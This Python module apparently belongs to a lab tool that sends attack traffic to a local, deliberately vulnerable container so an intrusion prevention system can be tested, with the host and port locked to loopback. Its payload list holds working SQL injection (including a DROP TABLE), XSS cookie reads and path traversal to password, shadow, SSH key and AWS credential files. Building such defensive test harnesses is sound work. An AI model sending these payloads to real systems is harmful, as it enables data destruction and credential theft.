"""Attack traffic against a running lab target, for the IPS to capture.

`IPS/tools/watch_lab.py` watches the target's network and logs what it
detects, which exercises live capture end to end.

These are real attack payloads, so two things are not configurable:

* The host is 127.0.0.1. A generator that can be aimed is a scanner.
* The port is the one docker says the target's own container is published on,
  so it cannot be walked across other services on this machine either.
"""

from __future__ import annotations

import dataclasses
import http.client
import socket
import time
from collections.abc import Iterator

from labctl import LabctlError
from labctl.catalog import Target
from labctl.docker_backend import LOOPBACK, Docker

#: So that a mistyped --count or --delay is not a flood.
MAX_COUNT = 2000
MIN_DELAY_SECONDS = 0.02
REQUEST_TIMEOUT_SECONDS = 10.0


class AttackError(LabctlError):
    """The run cannot start as asked."""


@dataclasses.dataclass(frozen=True)
class Payload:
    """One request, and the IPS signature it was written around.

    The tests check that `expects_pattern` is in what is sent and belongs to
    `expects_rule`. It is no promise about which rule names the alert: the IPS
    reports the pattern that ends earliest, so a traversal path to `id_rsa`
    trips the `../../` rule before the one for the key.
    """

    label: str
    method: str
    path: str
    expects_rule: str
    expects_pattern: str
    body: str | None = None

    def wire(self) -> str:
        """The whole request, exactly as `send_one` puts it on the wire.

        In one piece, because the IPS matches packet by packet. Written out
        here because an HTTP library would send the body separately, and may
        encode the path.
        """
        body = self.body or ""
        headers = [
            f"{self.method} {self.path} HTTP/1.1",
            "Host: localhost",
            # So that these are not taken for a real intrusion in a log.
            "User-Agent: labctl-attack/1.0 (lab traffic generator)",
            "Accept: */*",
            "Connection: close",
        ]
        if body:
            headers += ["Content-Type: application/json", f"Content-Length: {len(body.encode())}"]
        return "\r\n".join([*headers, "", body])


#: From the IPS's Configurations/rules.json. The IPS compares raw bytes and
#: does not decode them, so nothing here is URL-encoded unless the pattern is.
#: A space ends the request line, so a pattern with one goes in a body.
PAYLOADS: tuple[Payload, ...] = (
    # --- raw in the URL (pattern contains no space) ---
    Payload("sqli-union-encoded", "GET",
            "/rest/products/search?q=1'union%20select%20null,null--",
            "SQL Injection Attempt [2]", "union%20select"),
    Payload("sqli-sleep", "GET",
            "/rest/products/search?q=1'||sleep(5)--",
            "SQL Injection Attempt [12]", "||sleep("),
    Payload("sqli-benchmark", "GET",
            "/rest/products/search?q=1'||benchmark(1000000,md5(1))--",
            "SQL Injection Attempt [13]", "benchmark("),
    Payload("xss-script", "GET",
            "/#/search?q=<script>alert(1)</script>",
            "Cross-Site Scripting (XSS)", "<script"),
    Payload("xss-onerror", "GET",
            "/#/search?q=<img/src=x/onerror=alert(1)>",
            "HTML5 Event Handler Injection", "onerror=alert"),
    Payload("xss-cookie", "GET",
            "/#/search?q=<script>x=document.cookie</script>",
            "Cross-Site Scripting Attempt [7]", "document.cookie"),
    Payload("xss-js-uri", "GET",
            "/#/search?q=javascript:alert(1)",
            "JavaScript Event Handler Injection", "javascript:"),
    Payload("traversal-etc-passwd", "GET",
            "/ftp/../../../../etc/passwd",
            "Password File Access (Linux)", "/etc/passwd"),
    Payload("traversal-dotdot", "GET",
            "/ftp/../../../../etc/shadow",
            "Directory Traversal (Linux)", "/etc/shadow"),
    Payload("traversal-encoded", "GET",
            "/ftp/..%2f..%2f..%2fetc%2fshadow",
            "Path Traversal Attempt [3]", "..%2f..%2f"),
    Payload("traversal-proc", "GET",
            "/ftp/../../../../proc/self/environ",
            "Path Traversal (Absolute Path)", "/proc/self/environ"),
    Payload("traversal-windows", "GET",
            "/ftp/..\\..\\windows\\system32\\config\\sam",
            "Directory Traversal (Windows)", "\\windows\\system32"),
    Payload("secret-id-rsa", "GET",
            "/ftp/../../../../home/user/.ssh/id_rsa",
            "Credential or Secret Exposure [7]", ".ssh/id_rsa"),
    Payload("secret-aws", "GET",
            "/ftp/../../../../root/.aws/credentials",
            "Credential or Secret Exposure [6]", ".aws/credentials"),

    # --- in a request body (pattern contains a space) ---
    Payload("login-sqli-comment", "POST", "/rest/user/login",
            "SQL Injection (Comment-Based)", "' OR 1=1--",
            body='{"email":"\' OR 1=1--","password":"x"}'),
    Payload("login-sqli-boolean", "POST", "/rest/user/login",
            "SQL Injection (Boolean Blind)", "' OR '1'='1",
            body='{"email":"\' OR \'1\'=\'1","password":"x"}'),
    Payload("search-sqli-union", "POST", "/rest/products/search",
            "SQL Injection (Union Based)", "union select",
            body='{"q":"1\' union select null,null--"}'),
    Payload("search-sqli-time", "POST", "/rest/products/search",
            "SQL Injection (Time-Based)", "WAITFOR DELAY",
            body='{"q":"1\'; WAITFOR DELAY \'0:0:5\'--"}'),
    Payload("search-sqli-stacked", "POST", "/rest/products/search",
            "SQL Injection (Stacked Queries)", "; DROP TABLE",
            body='{"q":"1\'; DROP TABLE Users--"}'),
)


@dataclasses.dataclass(frozen=True)
class Attempt:
    """What happened to one request."""

    payload: Payload
    status: int | None
    error: str | None = None

    @property
    def delivered(self) -> bool:
        """Any status counts, a 404 too: the IPS inspects packets, not answers."""
        return self.status is not None


def _loopback_port(docker: Docker, target: Target) -> int:
    """The host port the target's container really answers on.

    From docker, not the catalog: if the catalog was edited while the container
    ran, its port may belong to something else on this machine by now.
    """
    bindings = docker.bindings(target)
    for port in target.ports:
        for binding in bindings:
            # 0.0.0.0 is what an old labctl left behind. It includes loopback.
            if binding.container_port == f"{port}/tcp" and binding.address in (LOOPBACK, "0.0.0.0"):
                return binding.host_port
    raise AttackError(f"docker reports no port of '{target.name}' published on {LOOPBACK}. "
                      f"Run `labctl down {target.name}` and then `labctl up {target.name}`.")


def send_one(port: int, payload: Payload) -> Attempt:
    """Send one payload. Never raises: a container that dies halfway through a
    run should cost the rest of the payloads, not the summary."""
    try:
        with socket.create_connection((LOOPBACK, port), REQUEST_TIMEOUT_SECONDS) as conn:
            conn.sendall(payload.wire().encode())
            with http.client.HTTPResponse(conn, method=payload.method) as response:
                response.begin()  # the status is all that is wanted
                return Attempt(payload, response.status)
    except Exception as exc:  # noqa: BLE001 - the answer comes from a vulnerable app
        return Attempt(payload, None, error=f"{type(exc).__name__}: {exc}")


def run(docker: Docker, target: Target, count: int = len(PAYLOADS),
        delay: float = 0.2) -> tuple[int, Iterator[Attempt]]:
    """The port to be attacked, and the attempts, each sent as it is asked for."""
    if not 1 <= count <= MAX_COUNT:
        raise AttackError(f"count must be between 1 and {MAX_COUNT}")
    port = _loopback_port(docker, target)

    def attempts() -> Iterator[Attempt]:
        for index in range(count):
            if index:
                time.sleep(max(delay, MIN_DELAY_SECONDS))
            yield send_one(port, PAYLOADS[index % len(PAYLOADS)])

    return port, attempts()
